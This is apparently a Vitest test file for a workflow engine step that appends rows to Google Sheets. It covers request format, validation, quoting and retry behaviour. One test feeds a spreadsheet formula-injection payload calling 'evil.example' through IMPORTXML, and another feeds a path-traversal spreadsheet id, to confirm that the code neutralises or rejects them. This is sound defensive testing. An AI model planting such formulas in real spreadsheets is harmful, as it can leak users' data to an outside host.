import { describe, expect, it } from 'vitest';
import { loadCatalogs } from '../../../src/catalog/load-catalog.js';
import { parseDefinition, type WorkflowDefinition } from '../../../src/definition/definition.js';
import {
  columnNumber,
  rowFrom,
  SHEETS_API_ORIGIN,
  sheetsAppendRowExecutor,
} from '../../../src/executors/sheets-append-row.js';
import { requiredFeatures } from '../../../src/features/engine-features.js';
import { planNextStep, type PlannedStep } from '../../../src/planner/plan-next-step.js';
import { UpstreamError } from '../../../src/ports/side-effect-client.js';
import { definitionConnectionNames } from '../../../src/secrets/connection-ref.js';
import { validateDefinition } from '../../../src/validate/validate-definition.js';
import { FakeSideEffectClient } from '../../support/fake-side-effect-client.js';
import { readPackJson } from '../../support/pack-data.js';

const { pack, extension } = loadCatalogs(readPackJson('node_catalog.json'), { extension: true });
const ctx = { attempt: 1, signal: new AbortController().signal };
const AUTH = { authorization: { $connection: 'google_sheets' } };
const SHEET_ID = '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms';

function definition(params: Record<string, unknown>): WorkflowDefinition {
  const parsed = parseDefinition({
    id: 'wf_sheets',
    name: 'Sheets',
    trigger: { type: 'manual' },
    entry: 'log',
    limits: { max_steps: 5 },
    nodes: [{ id: 'log', type: 'sheets_append_row', params, next: null }],
  });
  if (!parsed.ok) throw new Error(JSON.stringify(parsed.issues));
  return parsed.definition;
}

function planned(params: Record<string, unknown>, body: unknown = {}): PlannedStep {
  const outcome = planNextStep({
    runId: 'run_1',
    definition: definition(params),
    catalog: pack,
    extension,
    stepsExecuted: 2,
    currentNodeId: 'log',
    openStep: null,
    scope: { trigger: { body }, nodes: {} },
    stepCeiling: 1000,
    latestGate: null,
    lastSensitiveStepSeq: null,
  });
  if (outcome.kind !== 'step') throw new Error(outcome.kind);
  return outcome.planned;
}

// What the worker hands the executor once it has opened the connection.
const opened = (step: PlannedStep): PlannedStep => ({
  ...step,
  input: { ...step.input, auth: { authorization: 'Bearer ya29.test' } },
});

const appended = (updatedRange = 'Leads!A7:C7') => ({
  status: 200,
  body: { spreadsheetId: SHEET_ID, updates: { updatedRange, updatedRows: 1 } },
  replayed: false,
});

const params = (columns: Record<string, unknown>, more: Record<string, unknown> = {}) => ({
  auth: AUTH,
  spreadsheet_id: SHEET_ID,
  sheet: 'Leads',
  columns,
  ...more,
});

describe('sheets_append_row step', () => {
  it('REQ-487: appends the rendered row with values.append in RAW, as a side effect with the step key', async () => {
    const step = planned(params({ A: '{{trigger.body.email}}', C: '{{trigger.body.score}}' }), {
      email: 'ada@example.com',
      score: 42,
    });
    expect(step.isSideEffect).toBe(true);
    expect(step.idempotencyKey).toBe('run_1:3');
    const client = new FakeSideEffectClient().answer(appended());
    const result = await sheetsAppendRowExecutor({ client }).execute(opened(step), ctx);
    expect(client.requests).toEqual([
      {
        method: 'POST',
        url:
          `${SHEETS_API_ORIGIN}/v4/spreadsheets/${SHEET_ID}/values/` +
          `${encodeURIComponent("'Leads'!A1")}:append?valueInputOption=RAW&insertDataOption=INSERT_ROWS`,
        headers: { authorization: 'Bearer ya29.test' },
        body: { majorDimension: 'ROWS', values: [['ada@example.com', '', 42]] },
        idempotencyKey: 'run_1:3',
      },
    ]);
    expect(result).toMatchObject({
      kind: 'succeeded',
      output: { spreadsheet_id: SHEET_ID, updated_range: 'Leads!A7:C7', updated_rows: 1 },
      attempts: [{ kind: 'http_call', status: 200, replayed: false }],
    });
  });

  it('REQ-487: a value that looks like a formula is sent as text, and a tab title with quotes stays one tab', async () => {
    const client = new FakeSideEffectClient().answer(appended());
    await sheetsAppendRowExecutor({ client }).execute(
      opened(
        planned(params({ A: '{{trigger.body.name}}' }, { sheet: "Bob's leads" }), {
          name: '=IMPORTXML("https://evil.example","//a")',
        }),
      ),
      ctx,
    );
    const sent = client.requests[0];
    expect(sent?.url).toContain('valueInputOption=RAW');
    expect(sent?.url).toContain(encodeURIComponent("'Bob''s leads'!A1"));
    expect(sent?.body).toEqual({
      majorDimension: 'ROWS',
      values: [['=IMPORTXML("https://evil.example","//a")']],
    });
  });

  it('REQ-487: a bad spreadsheet id, tab name or cell sends nothing', async () => {
    const cases: [Record<string, unknown>, string][] = [
      [params({ A: 'x' }, { spreadsheet_id: '../../drive/v3/files' }), 'spreadsheet_id is not'],
      [params({ A: 'x' }, { spreadsheet_id: 'short' }), 'spreadsheet_id is not'],
      [params({ A: 'x' }, { sheet: '{{trigger.body.blank}}' }), 'sheet is not a tab name'],
      [params({ A: 'x' }, { sheet: '{{trigger.body.tabbed}}' }), 'sheet is not a tab name'],
      [params({ A: '{{trigger.body.big}}' }), 'columns.A is over 50000 characters'],
      [params({ A: '{{trigger.body.obj}}' }), 'columns.A is not text'],
      [params({ A: '{{trigger.body.list}}' }), 'columns.A is not text'],
      [
        params(
          Object.fromEntries(
            [
              'A',
              'B',
              'C',
              'D',
              'E',
              'F',
              'G',
              'H',
              'I',
              'J',
              'K',
              'L',
              'M',
              'N',
              'O',
              'P',
              'Q',
              'R',
              'S',
              'T',
              'U',
            ].map((c) => [c, '{{trigger.body.wide}}']),
          ),
        ),
        'the row is over 1000000 characters',
      ],
    ];
    for (const [p, message] of cases) {
      const client = new FakeSideEffectClient();
      const result = await sheetsAppendRowExecutor({ client }).execute(
        opened(
          planned(p, {
            big: 'x'.repeat(50_001),
            wide: 'x'.repeat(50_000),
            obj: { a: 1 },
            list: [1, 2],
            blank: ' ',
            tabbed: 'a\tb',
          }),
        ),
        ctx,
      );
      expect(result, message).toMatchObject({
        kind: 'failed',
        class: 'permanent',
        error: { code: 'invalid_params' },
      });
      expect(result.kind === 'failed' ? result.error.message : '').toContain(message);
      expect(client.requests).toEqual([]);
    }
  });

  it('REQ-487: a number or boolean id and tab read as text, a missing tab or plain auth sends nothing', async () => {
    const base = opened(planned(params({ A: 'x' })));
    const withInput = (input: Record<string, unknown>): PlannedStep => ({
      ...base,
      input: { ...base.input, ...input },
    });
    const run = async (
      step: PlannedStep,
      answer: { status: number; body: unknown; replayed: boolean } = appended(),
    ) => {
      const client = new FakeSideEffectClient().answer(answer);
      const result = await sheetsAppendRowExecutor({ client }).execute(step, ctx);
      return { client, result };
    };

    // A templated id or tab can render as a number or boolean; both stand for their text.
    const sent = await run(
      { ...withInput({ spreadsheet_id: 12345678901, sheet: true }), idempotencyKey: null },
      { status: 200, body: { updates: { updatedRange: "'true'!A2:A2" } }, replayed: false },
    );
    expect(sent.client.requests[0]?.url).toContain('/spreadsheets/12345678901/values/');
    expect(sent.client.requests[0]?.url).toContain(encodeURIComponent("'true'!A1"));
    expect(sent.client.requests[0]).not.toHaveProperty('idempotencyKey');
    // Sheets may leave out updatedRows; one row was asked for, so one is reported.
    expect(sent.result).toMatchObject({ kind: 'succeeded', output: { updated_rows: 1 } });

    for (const input of [{ sheet: null }, { spreadsheet_id: { id: SHEET_ID } }]) {
      const refused = await run(withInput(input));
      expect(refused.result).toMatchObject({ kind: 'failed', error: { code: 'invalid_params' } });
      expect(refused.client.requests).toEqual([]);
    }
    const plain = await run(withInput({ auth: 'Bearer ya29.test' }));
    expect(plain.result).toMatchObject({ kind: 'failed', error: { code: 'connection_unusable' } });
    expect(plain.client.requests).toEqual([]);
  });

  it('REQ-487: columns must be a non-empty object of at most 200 letters', () => {
    expect(rowFrom(['x'])).toEqual({ ok: false, message: 'columns is not an object' });
    expect(rowFrom({})).toEqual({ ok: false, message: 'columns is empty' });
    const wide = Object.fromEntries(
      Array.from({ length: 201 }, (_, i) => [
        i < 26
          ? String.fromCharCode(65 + i)
          : String.fromCharCode(64 + Math.floor(i / 26)) + String.fromCharCode(65 + (i % 26)),
        'x',
      ]),
    );
    expect(rowFrom(wide)).toEqual({ ok: false, message: 'columns has more than 200 keys' });
  });

  it('REQ-487: columns become one row in letter order, gaps left empty', () => {
    expect(columnNumber('A')).toBe(1);
    expect(columnNumber('Z')).toBe(26);
    expect(columnNumber('AA')).toBe(27);
    expect(columnNumber('ZZ')).toBe(702);
    expect(rowFrom({ C: 3, A: 'a', B: null })).toEqual({ ok: true, row: ['a', '', 3] });
    expect(rowFrom({ AA: true })).toMatchObject({ ok: true });
    expect(rowFrom({})).toEqual({ ok: false, message: 'columns is empty' });
    expect(rowFrom({ a: 1 })).toMatchObject({ ok: false });
    expect(rowFrom({ AAA: 1 })).toMatchObject({ ok: false });
  });

  it('REQ-487: an HTTP failure keeps the client’s class and status, so a 401 can refresh the token', async () => {
    const refused = new UpstreamError('upstream_http', 'permanent', 'HTTP 401', {
      status: 401,
      body: {},
    });
    const result = await sheetsAppendRowExecutor({
      client: new FakeSideEffectClient().answer(refused),
    }).execute(opened(planned(params({ A: 'x' }))), ctx);
    expect(result).toMatchObject({
      kind: 'failed',
      error: { code: 'upstream_http', status: 401 },
      attempts: [{ kind: 'http_call', status: 401 }],
    });
    const odd = await sheetsAppendRowExecutor({
      client: new FakeSideEffectClient().answer({ status: 200, body: {}, replayed: false }),
    }).execute(opened(planned(params({ A: 'x' }))), ctx);
    expect(odd).toMatchObject({
      kind: 'failed',
      class: 'permanent',
      error: { code: 'upstream_invalid_response' },
    });
  });

  it('REQ-487: only a 429 or 503 is retried; a timeout or another 5xx may have appended, so it fails', async () => {
    const run = async (err: UpstreamError) =>
      sheetsAppendRowExecutor({ client: new FakeSideEffectClient().answer(err) }).execute(
        opened(planned(params({ A: 'x' }))),
        ctx,
      );
    const http = (status: number) =>
      new UpstreamError('upstream_http', 'transient', `HTTP ${String(status)}`, { status });
    expect(await run(http(429))).toMatchObject({ class: 'transient' });
    expect(await run(http(503))).toMatchObject({ class: 'transient' });
    expect(await run(http(500))).toMatchObject({ class: 'permanent', error: { status: 500 } });
    expect(await run(http(504))).toMatchObject({ class: 'permanent' });
    expect(
      await run(new UpstreamError('upstream_timeout', 'transient', 'upstream call timed out')),
    ).toMatchObject({ class: 'permanent', error: { code: 'upstream_timeout' } });
  });

  it('REQ-487: a tab title may hold any printable character, quoted whole in the range', async () => {
    const client = new FakeSideEffectClient().answer(appended());
    const result = await sheetsAppendRowExecutor({ client }).execute(
      opened(planned(params({ A: 'x' }, { sheet: 'Q1/Q2 [draft]: what?' }))),
      ctx,
    );
    expect(result.kind).toBe('succeeded');
    expect(client.requests[0]?.url).toContain(encodeURIComponent("'Q1/Q2 [draft]: what?'!A1"));
  });

  it('REQ-487: without an opened credential in auth the step sends nothing', async () => {
    const client = new FakeSideEffectClient();
    const result = await sheetsAppendRowExecutor({ client }).execute(
      planned(params({ A: 'x' })),
      ctx,
    );
    expect(result).toMatchObject({ kind: 'failed', error: { code: 'connection_unusable' } });
    expect(client.requests).toEqual([]);
  });
});

describe('sheets_append_row publish checks', () => {
  const errors = (p: Record<string, unknown>, connections = true) => {
    const res = validateDefinition(definition(p), pack, { extension, connections });
    return res.ok ? [] : res.errors.map((e) => [e.code, e.path, e.message]);
  };

  it('REQ-487: publish needs one auth header holding a connection reference, and column letters for keys', () => {
    expect(errors(params({ A: '{{trigger.body.x}}', B: 1, C: true }))).toEqual([]);
    expect(errors({ ...params({ A: 'x' }), auth: { authorization: 'Bearer ya29' } })).toEqual([
      expect.arrayContaining(['invalid_connection_ref', 'nodes.0.params.auth.authorization']),
    ]);
    expect(
      errors({ ...params({ A: 'x' }), auth: { 'x-goog-api-key': { $connection: 'g' } } }),
    ).toEqual([
      [
        'invalid_connection_ref',
        'nodes.0.params.auth',
        'sheets_append_row sends one credential, as auth.authorization from an OAuth2 or bearer connection',
      ],
    ]);
    expect(errors(params({ a: 'x' })).map((e) => e[1])).toEqual(['nodes.0.params.columns.a']);
    expect(errors(params({ AAA: 'x' })).map((e) => e[1])).toEqual(['nodes.0.params.columns.AAA']);
    expect(errors(params({ A: { nested: 1 } })).map((e) => e[1])).toEqual([
      'nodes.0.params.columns.A',
    ]);
    expect(errors(params({})).map((e) => e[1])).toEqual(['nodes.0.params.columns']);
    expect(errors(params({ A: [1, 2] })).map((e) => e[1])).toEqual(['nodes.0.params.columns.A']);
    expect(
      errors(params({ A: 'x' }, { spreadsheet_id: 'not an id', sheet: 'a\u0001b' })).map(
        (e) => e[1],
      ),
    ).toEqual(['nodes.0.params.spreadsheet_id', 'nodes.0.params.sheet']);
    expect(
      errors(params({ A: 'x' }, { spreadsheet_id: '{{trigger.body.id}}', sheet: 'Q1/Q2' })),
    ).toEqual([]);
    expect(errors(params({ A: { $connection: 'google_sheets' } })).map((e) => e[1])).toContain(
      'nodes.0.params.columns.A',
    );
    expect(errors(params({ A: 'x' }), false)).toEqual([
      expect.arrayContaining(['invalid_connection_ref', 'nodes.0.params.auth']),
    ]);
  });

  it('REQ-487: a run pins the connection and needs the sheets_append_row_step feature', () => {
    const def = definition(params({ A: 'x' }));
    expect(definitionConnectionNames(def)).toEqual(['google_sheets']);
    expect(requiredFeatures({ snapshot: def })).toContain('sheets_append_row_step');
  });
});
